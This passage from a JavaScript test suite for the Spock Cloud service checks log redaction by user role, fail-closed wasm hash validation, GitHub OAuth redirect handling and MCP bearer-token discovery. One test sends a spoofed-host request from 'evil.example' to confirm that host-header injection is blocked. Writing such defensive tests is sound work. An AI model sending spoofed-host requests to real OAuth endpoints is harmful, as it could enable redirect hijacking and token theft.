        "Campaign started: org/repo@abcdef1234 · model=@cf/deepseek-ai/deepseek-v4.1-flash-1017 · thinking=medium · max_tokens=8192 · gateway=default · budget=$2.00 · max_tokens_total=500,000 · duration=30m";
      const cleanStart = sanitizeCampaignLogMessageForUser(startLog);
      assert.equal(cleanStart, "Campaign started: org/repo@abcdef1234 · duration=30m");

      const budgetMsg = "Budget cap reached ($2.0123 / $2.00).";
      assert.equal(sanitizeCampaignSummaryForUser(budgetMsg), "Budget cap reached.");

      const spockToolLog = "run_spock_check(model=BankModel)";
      assert.equal(sanitizeCampaignLogMessageForUser(spockToolLog), spockToolLog);

      // MCP scope === "user" redacts status summary & logs; operator preserves them.
      const { storage } = makeStorageTables();
      const mcpDepsBase = {
        storage,
        version: "0.18.0",
        getCampaignStatus: async () => ({
          campaign: { id: "c1", repo: "acme/r", status: "budget_exhausted" },
          state: { status: "budget_exhausted", iteration: 4, summary: budgetMsg, lastError: "gateway=prod failed" },
          findings: [],
        }),
        getCampaignLogs: async () => ({
          logs: [
            { seq: 1, ts: 1, level: "info", message: startLog },
            { seq: 2, ts: 2, level: "warn", message: budgetMsg },
          ],
        }),
      };

      const userStatusRes = await handleMcpRequest(
        new Request("https://spock.cloud/mcp", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            jsonrpc: "2.0",
            id: 1,
            method: "tools/call",
            params: { name: "spock_cloud_campaign_status", arguments: { campaign_id: "c1" } },
          }),
        }),
        { ...mcpDepsBase, scope: "user" },
      );
      const userStatusPayload = JSON.parse((await userStatusRes.json()).result.content[0].text);
      assert.equal(userStatusPayload.state.summary, "Budget cap reached.");
      assert.doesNotMatch(userStatusPayload.state.lastError, /gateway=/);

      const userLogsRes = await handleMcpRequest(
        new Request("https://spock.cloud/mcp", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            jsonrpc: "2.0",
            id: 2,
            method: "tools/call",
            params: { name: "spock_cloud_campaign_logs", arguments: { campaign_id: "c1" } },
          }),
        }),
        { ...mcpDepsBase, scope: "user" },
      );
      const userLogsPayload = JSON.parse((await userLogsRes.json()).result.content[0].text);
      assert.equal(userLogsPayload.logs[0].message, "Campaign started: org/repo@abcdef1234 · duration=30m");
      assert.equal(userLogsPayload.logs[1].message, "Budget cap reached.");

      const opLogsRes = await handleMcpRequest(
        new Request("https://spock.cloud/mcp", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            jsonrpc: "2.0",
            id: 3,
            method: "tools/call",
            params: { name: "spock_cloud_campaign_logs", arguments: { campaign_id: "c1" } },
          }),
        }),
        { ...mcpDepsBase, scope: "operator" },
      );
      const opLogsPayload = JSON.parse((await opLogsRes.json()).result.content[0].text);
      assert.equal(opLogsPayload.logs[0].message, startLog, "operator logs keep full telemetry");

      // Portal GET /api/campaigns/:id redacts for non-admin, preserves for admin!
      await withWorkerModule(async (mod) => {
        const { tables, storage: pStorage } = makeStorageTables();
        await pStorage.createCampaign({
          id: "c-portal-log",
          repo: "acme/r",
          baseSha: "a".repeat(40),
          visibility: "public",
          durationMs: 60_000,
          user: "github:alice",
        });
        const aliceSid = "sess-portal-log-alice";
        await pStorage.putPortalSession(await sha256Hex(new TextEncoder().encode(aliceSid)), {
          id: "sa",
          githubUserId: 501,
          login: "alice",
          name: "Alice",
          maintainedRepos: [{ repo: "acme/r", role: "admin", installationId: 1, private: false }],
          createdAt: Date.now(),
          expiresAt: Date.now() + 3600_000,
        });
        const adminSid = "sess-portal-log-admin";
        await pStorage.putPortalSession(await sha256Hex(new TextEncoder().encode(adminSid)), {
          id: "sadm",
          githubUserId: 502,
          login: "rootadmin",
          name: "Root",
          maintainedRepos: [],
          createdAt: Date.now(),
          expiresAt: Date.now() + 3600_000,
        });
        await pStorage.setUserTier(502, "admin", "bootstrap");

        const pEnv = {
          __tables: tables,
          CAMPAIGN_AGENT: {
            getByName() {
              return {
                async fetch(url) {
                  if (String(url).includes("/status")) {
                    return Response.json({ state: { status: "budget_exhausted", summary: budgetMsg } });
                  }
                  return Response.json({ logs: [{ seq: 1, ts: 1, level: "info", message: startLog }] });
                },
              };
            },
          },
        };

        const nonAdminGet = await mod.publicApp.fetch(
          new Request("https://spock.cloud/api/campaigns/c-portal-log", {
            headers: { cookie: `spock_gh_session=${aliceSid}` },
          }),
          pEnv,
          fakeExecCtx,
        );
        assert.equal(nonAdminGet.status, 200);
        const nonAdminBody = await nonAdminGet.json();
        assert.equal(nonAdminBody.agent.summary, "Budget cap reached.");
        assert.equal(nonAdminBody.logs[0].message, "Campaign started: org/repo@abcdef1234 · duration=30m");

        const adminGet = await mod.publicApp.fetch(
          new Request("https://spock.cloud/api/campaigns/c-portal-log", {
            headers: { cookie: `spock_gh_session=${adminSid}` },
          }),
          pEnv,
          fakeExecCtx,
        );
        assert.equal(adminGet.status, 200);
        const adminBody = await adminGet.json();
        assert.equal(adminBody.agent.summary, budgetMsg);
        assert.equal(adminBody.logs[0].message, startLog);
      });
    });

    it("R5-B-03: SpockRunner.syncCwasmSnapshots validates 64-hex wasmHash and sends x-spock-wasm-hash header on PUT /internal/cwasm/:id", async () => {
      await withWorkerModule(async (mod) => {
        const { tables, storage } = makeStorageTables();
        const fakeR2 = makeFakeR2();
        const wasmHash = "f".repeat(64);
        const specHash = "e".repeat(64);
        await storage.putArtifact(specHash, "spec", "app.spock", new TextEncoder().encode("spec"));

        // 1. Valid wasmHash from KeystoneDB SnapshotRecord metadata
        await fakeR2.put("snapshots/cwasm-meta", new Uint8Array([1, 2, 3]));
        await storage.saveSnapshotMeta({
          id: "cwasm-meta",
          kind: "cwasm",
          wasmHash,
          r2Key: "snapshots/cwasm-meta",
          size: 3,
          user: "op",
          createdAt: Date.now(),
        });

        // 2. Fallback wasmHash from R2 customMetadata when KeystoneDB meta is absent
        const r2OnlyHash = "9".repeat(64);
        await fakeR2.put("snapshots/cwasm-r2only", new Uint8Array([4, 5, 6]), {
          customMetadata: { wasmHash: r2OnlyHash },
        });

        // 3. Missing/invalid wasmHash must fail closed (never PUT to container)
        await fakeR2.put("snapshots/cwasm-bad", new Uint8Array([7, 8, 9]), {
          customMetadata: { wasmHash: "not-a-sha256" },
        });

        const seenPutHeaders = new Map();
        const doStore = new Map();
        let running = false;
        const port = {
          async fetch(url, init) {
            const u = new URL(String(url));
            if (u.pathname === "/health") return Response.json({ ok: true });
            if (u.pathname === "/internal/artifacts/check") {
              return Response.json({ present: [specHash], missing: [] });
            }
            if (u.pathname === "/internal/cwasm/check") {
              const body = JSON.parse(init.body);
              return Response.json({ present: [], missing: body.ids });
            }
            if (u.pathname.startsWith("/internal/cwasm/")) {
              seenPutHeaders.set(u.pathname, new Headers(init?.headers).get("x-spock-wasm-hash"));
              return Response.json({ ok: true });
            }
            return Response.json({ ok: true });
          },
        };
        const ctx = {
          id: { toString: () => "runner-r5-cwasm" },
          waitUntil() {},
          blockConcurrencyWhile: (fn) => fn(),
          storage: {
            get: async (k) => doStore.get(k),
            put: async (k, v) => { doStore.set(k, v); },
          },
          container: {
            get running() { return running; },
            images: { runner: "runner-img:v1" },
            start() { running = true; },
            setInactivityTimeout: async () => {},
            monitor: () => new Promise(() => {}),
            getTcpPort: () => port,
          },
        };

        const runner = new mod.SpockRunner(ctx, { __tables: tables, SNAPSHOTS: fakeR2 });

        // Test meta.wasmHash path
        const res1 = await runner.fetch(
          new Request("http://runner/internal/test", {
            method: "POST",
            headers: { "content-type": "application/json" },
            body: JSON.stringify({
              files: [{ path: "app.spock", hash: specHash }],
              spec: "app.spock",
              test_name: "t",
              seed_start: 0,
              seed_end: 1,
              cwasm_snapshot_id: "cwasm-meta",
            }),
          }),
        );
        assert.equal(res1.status, 200);
        assert.equal(seenPutHeaders.get("/internal/cwasm/cwasm-meta"), wasmHash);

        // Test R2 customMetadata.wasmHash fallback path
        const res2 = await runner.fetch(
          new Request("http://runner/internal/test", {
            method: "POST",
            headers: { "content-type": "application/json" },
            body: JSON.stringify({
              files: [{ path: "app.spock", hash: specHash }],
              spec: "app.spock",
              test_name: "t",
              seed_start: 0,
              seed_end: 1,
              cwasm_snapshot_id: "cwasm-r2only",
            }),
          }),
        );
        assert.equal(res2.status, 200);
        assert.equal(seenPutHeaders.get("/internal/cwasm/cwasm-r2only"), r2OnlyHash);

        // Test invalid wasmHash fails closed (500 error, NO PUT sent)
        const res3 = await runner.fetch(
          new Request("http://runner/internal/test", {
            method: "POST",
            headers: { "content-type": "application/json" },
            body: JSON.stringify({
              files: [{ path: "app.spock", hash: specHash }],
              spec: "app.spock",
              test_name: "t",
              seed_start: 0,
              seed_end: 1,
              cwasm_snapshot_id: "cwasm-bad",
            }),
          }),
        );
        assert.equal(res3.status, 500);
        assert.equal(seenPutHeaders.has("/internal/cwasm/cwasm-bad"), false, "invalid wasmHash must never PUT cwasm");
      });
    });
  });
  });

  describe("GitHub OAuth canonical-host redirect_uri", () => {
    it("sets and exchanges matching redirect_uri for canonical https://cloud.spocklang.dev", async () => {
      await withWorkerModule(async (mod) => {
        const expectedRedirectUri = "https://cloud.spocklang.dev/auth/github/callback";
        const { tables } = makeStorageTables();
        const portalEnv = {
          SPOCK_PUBLIC_PORTAL: "1",
          GITHUB_APP_CLIENT_ID: "Iv23testclientid",
          GITHUB_APP_CLIENT_SECRET: "gh-secret-test",
          __tables: tables,
        };

        // 1. Login redirect includes canonical redirect_uri and sets state cookie
        const loginRes = await mod.publicApp.fetch(
          new Request("https://cloud.spocklang.dev/auth/github?next=%2Frepos"),
          portalEnv,
          { waitUntil() {} },
        );
        assert.equal(loginRes.status, 302);
        const loc = new URL(loginRes.headers.get("location"));
        assert.equal(loc.origin + loc.pathname, "https://github.com/login/oauth/authorize");
        assert.equal(loc.searchParams.get("client_id"), "Iv23testclientid");
        assert.equal(loc.searchParams.get("redirect_uri"), expectedRedirectUri);
        const state = loc.searchParams.get("state");
        assert.ok(state && state.length >= 16);

        // 2. Callback passes the exact same redirect_uri to GitHub token exchange
        const origFetch = globalThis.fetch;
        let capturedTokenBody = null;
        globalThis.fetch = async (url, init) => {
          const u = String(url);
          if (u === "https://github.com/login/oauth/access_token") {
            capturedTokenBody = JSON.parse(String(init?.body ?? "{}"));
            return new Response(JSON.stringify({ access_token: "ghu_test_tok" }), {
              status: 200,
              headers: { "content-type": "application/json" },
            });
          }
          if (u === "https://api.github.com/user") {
            return new Response(JSON.stringify({ id: 42, login: "octocat" }), {
              status: 200,
              headers: { "content-type": "application/json" },
            });
          }
          if (u.startsWith("https://api.github.com/user/repos")) {
            return new Response(JSON.stringify([]), {
              status: 200,
              headers: { "content-type": "application/json" },
            });
          }
          throw new Error(`unexpected fetch: ${u}`);
        };
        try {
          const cbRes = await mod.publicApp.fetch(
            new Request(`https://cloud.spocklang.dev/auth/github/callback?code=gh-code-123&state=${state}`, {
              headers: {
                cookie: `spock_gh_oauth_state=${state}; spock_gh_next=%2Frepos`,
              },
            }),
            portalEnv,
            { waitUntil() {} },
          );
          assert.equal(cbRes.status, 302);
          assert.equal(cbRes.headers.get("location"), "/repos");
          assert.deepEqual(capturedTokenBody, {
            client_id: "Iv23testclientid",
            client_secret: "gh-secret-test",
            code: "gh-code-123",
            redirect_uri: expectedRedirectUri,
          });

          // 3. Legacy /portal/api/auth/callback transition alias still works on canonical host
          capturedTokenBody = null;
          const legacyAliasRes = await mod.publicApp.fetch(
            new Request(`https://cloud.spocklang.dev/portal/api/auth/callback?code=gh-code-456&state=${state}`, {
              headers: {
                cookie: `spock_gh_oauth_state=${state}; spock_gh_next=%2F`,
              },
            }),
            portalEnv,
            { waitUntil() {} },
          );
          assert.equal(legacyAliasRes.status, 302);
          assert.equal(legacyAliasRes.headers.get("location"), "/");
          assert.deepEqual(capturedTokenBody, {
            client_id: "Iv23testclientid",
            client_secret: "gh-secret-test",
            code: "gh-code-456",
          });
        } finally {
          globalThis.fetch = origFetch;
        }
      });
    });

    it("redirects legacy spock-cloud.leostera.dev auth routes to canonical cloud.spocklang.dev without setting cookies", async () => {
      await withWorkerModule(async (mod) => {
        const portalEnv = {
          SPOCK_PUBLIC_PORTAL: "1",
          GITHUB_APP_CLIENT_ID: "Iv23testclientid",
          GITHUB_APP_CLIENT_SECRET: "gh-secret-test",
        };

        for (const pathAndQuery of [
          "/auth/github?next=%2Frepos",
          "/auth/github/login?next=%2F",
          "/auth/github/callback?code=abc&state=xyz",
          "/portal/api/auth/callback?code=abc&state=xyz",
        ]) {
          const res = await mod.publicApp.fetch(
            new Request(`https://spock-cloud.leostera.dev${pathAndQuery}`),
            portalEnv,
            { waitUntil() {} },
          );
          assert.equal(res.status, 302, `expected 302 for ${pathAndQuery}`);
          assert.equal(
            res.headers.get("location"),
            `https://cloud.spocklang.dev${pathAndQuery}`,
            `expected canonical redirect for ${pathAndQuery}`,
          );
          assert.equal(
            res.headers.get("set-cookie"),
            null,
            `must not set any cookie on legacy host for ${pathAndQuery}`,
          );
        }
      });
    });

    it("omits redirect_uri for untrusted hosts (host-header injection defense) and preserves localhost dev", async () => {
      await withWorkerModule(async (mod) => {
        const portalEnv = {
          SPOCK_PUBLIC_PORTAL: "1",
          GITHUB_APP_CLIENT_ID: "Iv23testclientid",
          GITHUB_APP_CLIENT_SECRET: "gh-secret-test",
        };

        const evilRes = await mod.publicApp.fetch(
          new Request("https://evil.example/auth/github?next=%2F"),
          portalEnv,
          { waitUntil() {} },
        );
        assert.equal(evilRes.status, 302);
        const evilLoc = new URL(evilRes.headers.get("location"));
        assert.equal(evilLoc.searchParams.get("redirect_uri"), null);

        const httpSpoofRes = await mod.publicApp.fetch(
          new Request("http://cloud.spocklang.dev/auth/github?next=%2F"),
          portalEnv,
          { waitUntil() {} },
        );
        assert.equal(httpSpoofRes.status, 302);
        assert.equal(new URL(httpSpoofRes.headers.get("location")).searchParams.get("redirect_uri"), null);

        const localRes = await mod.publicApp.fetch(
          new Request("http://localhost:5173/auth/github?next=%2F"),
          portalEnv,
          { waitUntil() {} },
        );
        assert.equal(localRes.status, 302);
        assert.equal(
          new URL(localRes.headers.get("location")).searchParams.get("redirect_uri"),
          "http://localhost:5173/auth/github/callback",
        );
      });
    });
  });
  it("MCP OAuth discovery: RFC 9728 bearer-only metadata and explicit no-OAuth responses", async () => {
    await withWorkerModule(async (mod) => {
      const env = {};
      const ctx = { waitUntil() {} };
      for (const app of [mod.publicApp, mod.app]) {
        for (const path of [
          "/.well-known/oauth-protected-resource",
          "/.well-known/oauth-protected-resource/mcp",
        ]) {
          const res = await app.fetch(
            new Request(`https://cloud.spocklang.dev${path}`),
            env,
            ctx,
          );
          assert.equal(res.status, 200, path);
          assert.match(res.headers.get("content-type") ?? "", /application\/json/);
          const body = await res.json();
          assert.equal(body.resource, "https://cloud.spocklang.dev/mcp");
          assert.deepEqual(body.bearer_methods_supported, ["header"]);
          assert.equal("authorization_servers" in body, false);
        }
        for (const path of [
          "/.well-known/oauth-authorization-server",
          "/.well-known/openid-configuration",
        ]) {
          const res = await app.fetch(
            new Request(`https://cloud.spocklang.dev${path}`),
            env,
            ctx,
          );
          assert.equal(res.status, 404, path);
          assert.match(res.headers.get("content-type") ?? "", /application\/json/);
          const body = await res.json();
          assert.match(body.error, /does not expose an OAuth authorization server/);
          assert.match(body.detail, /Authorization: Bearer/);
        }
      }

      const unauth = await mod.publicApp.fetch(
        new Request("https://cloud.spocklang.dev/mcp", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "tools/list" }),
        }),
        env,
        ctx,
      );
      assert.equal(unauth.status, 401);
      assert.equal(
        unauth.headers.get("www-authenticate"),
        'Bearer realm="spock-cloud", resource_metadata="https://cloud.spocklang.dev/.well-known/oauth-protected-resource"',
      );
      const body = await unauth.json();
      assert.match(body.error, /Authorization: Bearer <token>/);
      assert.match(body.error, /no OAuth/);

      // The worker routing config must send /.well-known/* to the Worker, not the SPA.
      const configSrc = readFileSync(resolve(import.meta.dirname, "../cloudflare.config.ts"), "utf8");
      assert.match(configSrc, /"\/\.well-known\/\*"/);
    });
  });

});
